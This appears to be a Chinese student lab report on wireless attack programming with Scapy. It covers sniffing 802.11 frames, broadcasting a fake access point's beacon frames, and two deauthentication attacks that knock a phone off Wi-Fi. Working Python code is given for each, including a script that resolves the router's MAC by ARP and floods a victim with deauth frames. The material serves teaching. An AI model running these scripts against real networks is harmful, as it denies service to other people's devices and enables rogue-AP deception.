# 实验5：基于 Scapy 的无线网络攻防编程实践
---
## 实验任务
- 实验一：使用 Scapy 进行无线网络嗅探
- 实验二：使用 Scapy 创建虚假 AP
- 实验三：使用 Scapy 断开设备与 WiFi 的连接
---
## 实验内容
### 实验一：使用 Scapy 进行无线网络嗅探
**步骤一：使用 Scapy 查找所有 Wifi 设备**
- 导入scapy库
- 查找无线网卡名称
- IFACE_NAME为网卡描述，使用它作为接口
- 使用sniff()函数进行嗅探
![](./img/查找wifi设备.png)

**步骤二：使用 Scapy 查找并打印所有检测到的数据包类型和地址**
```python
import sys
from scapy.all import *

# 定义无线网卡接口名称
IFACE_NAME = "wlan0mon"

# 创建一个集合，用于存储已发现的设备MAC地址
devices = set()

# 定义一个处理数据包的函数
def PacketHandler(pkt):
    # 检查数据包是否包含802.11层
    if pkt.haslayer(Dot11):
        # 获取数据包的Dot11层
        dot11_layer = pkt.getlayer(Dot11)
        # 检查数据包的源MAC地址是否存在，并且是否不在已发现的设备集合中
        if dot11_layer.addr2 and (dot11_layer.addr2 not in devices):
            # 将源MAC地址添加到已发现的设备集合中
            devices.add(dot11_layer.addr2)
            # 打印已发现的设备数量、源MAC地址和数据包的类型
            print(len(devices), dot11_layer.addr2, dot11_layer.payload.name)

# 使用Scapy的sniff()函数捕获网络数据包
# iface参数指定捕获数据包的网络接口
# count参数指定捕获的数据包数量
# prn参数指定处理捕获到的数据包的函数
sniff(iface=IFACE_NAME, count=100, prn=PacketHandler)
```
![](./img/查找数据包类型和地址.png)

### 实验二：使用 Scapy 构建无线网络数据帧
**步骤一：安装并配置环境**
- 1. 安装scapy-fakeap
- 2. 配置无线网卡进入 Monitor 模式

**步骤二：使用 Scapy 构建无线网络数据帧**
- 1. 首先我们需要生成一个随机的MAC地址
- 2. 设置我们想要创建的接入点的名称
- 3. 创建一个 802.11 帧，方式如下。
- 4. 构建完整个帧并完成发送
```python
# 定义一个802.11帧
dot11 = Dot11(type=0, # type=0：这表示这是⼀个管理帧。
        subtype=8, # subtype=8： 这将表明此管理帧是 beacon 帧。
        addr1="ff:ff:ff:ff:ff:ff"， # addr1：定义⽬标 MAC 地址。
        addr2=sender, # addr2：定义发送者的 MAC 地址。
        addr3=sender) # addr3：定义 AP 的 MAC 地址。
```
```python
from scapy.all import *

# 定义无线网卡接口名称
interface = "wlan0mon"

# 这将是发送方的MAC地址
# 这里生成一个随机的MAC地址
sender = RandMAC()

# 分配接入点名称
access_point_name = "manbo"

# 这里我们定义802.11帧
dot11 = Dot11(
    type=0,
    subtype=8,
    addr1="ff:ff:ff:ff:ff:ff",  # 目标MAC地址（广播地址）
    addr2=sender,  # 源MAC地址（随机生成）
    addr3=sender   # 发送方MAC地址
)

# 定义信标帧
beacon = Dot11Beacon()
# 在帧中分配SSID
e_SSID = Dot11Elt(
    ID="SSID",
    info=access_point_name,  # SSID名称
    len=len(access_point_name)  # SSID长度
)

# 堆叠所有层并添加RadioTap层
frame = RadioTap() / dot11 / beacon / e_SSID

# 在第2层发送帧，每100毫秒发送一次
# 使用interface接口循环发送
sendp(
    frame,
    inter=0.1,  # 发送间隔（秒）
    iface=interface,  # 发送接口
    loop=1  # 循环发送
)
```
运行脚本同时开启新终端进行抓包，发现刚创建的虚假AP manbo
![](./img/运行脚本.png)
![](./img/抓包.png)

### 实验三：使用 Scapy 断开设备与 Wi-Fi 的连接
**场景一：攻击者未接入无线网络**
- 攻击目标：攻击者尝试执行 Deauthentication 攻击，使所有设备均无法连接目标路由器
- 过程：
  - 1. 使用 Scapy 定义取消认证数据帧
  - 2. 构建取消认证数据帧发送函数
  - 3. 设置相关参数进行攻击

```python
from scapy.all import *

def disconnect_user(mac_address, access_point, interface):
    packet = RadioTap() / Dot11(addr1=mac_address,addr2=access_point,addr3=access_point)/ Dot11Deauth(reason=7)
    sendp(packet, inter=0.01, count=500,iface=interface, verbose=1)

disconnect_user("ca:4d:b8:60:74:f0","5C:6D:B7:57:F4:5F","wlan0mon")
```
![](./img/执行攻击1.png)
攻击后手机掉线无线网络

**场景二:攻击者与受害者均接入同一无线网络**
- 攻击目标：攻击者已获得受害者 IP 地址，尝试执行 Deauthentication 攻击，使受害者设备与目标路由器的连接断开。
- 过程：
  - 1. 获得 AP 的 IP 地址
  - 2. 获得 AP 的 MAC 地址
  - 3. 基于 IP 地址获得受害者的 MAC 地址
  - 4. 发起 Deauthentication 攻击

```python
from scapy.all import *
import socket
import netifaces as ni

def getting_ip_of_access_point():
    # 获取默认网关地址作为AP的IP地址
    gateways = ni.gateways()
    default_gateway = gateways['default'][ni.AF_INET][0]
    return default_gateway

def get_mac_address(ip_address, interface):
    # 使用ARP请求获取MAC地址
    arp = ARP(pdst=ip_address)
    result = sr1(arp, iface=interface, verbose=0, timeout=2)
    if result:
        return result.hwsrc
    else:
        return None

def disconnect_user(mac_address, access_point_mac, interface):
    # 构造解除认证帧
    packet = RadioTap() / Dot11(addr1=mac_address, addr2=access_point_mac, addr3=access_point_mac) / Dot11Deauth(reason=7)
    # 发送解除认证帧
    sendp(packet, inter=0.01, count=500, iface=interface, verbose=1)

def main():
    device_ip = '192.168.8.164'  # 受害者的IP地址
    interface = 'wlan0mon'  # 请根据实际情况修改接口名称
    device_mac = 'xxxxxxxxx'  # 填入受害者mac地址，此处隐藏本人设备mac

    # 获取AP的IP地址
    router_ip = getting_ip_of_access_point()
    print("AP的IP地址：", router_ip)

    # 获取AP的MAC地址
    mac_address_access_point = get_mac_address(router_ip, interface)
    if not mac_address_access_point:
        print("无法获取AP的MAC地址，请检查网络连接或接口名称。")
        return
    print("AP的MAC地址：", mac_address_access_point)

    # 发起Deauthentication攻击
    print("开始对受害者设备", device_mac, "发起Deauthentication攻击")
    disconnect_user(device_mac, mac_address_access_point, interface)

if __name__ == "__main__":
    main()
```
![](./img/执行攻击2.png)
可以发现手机掉线无线网络
![](./img/网络断开.jpg)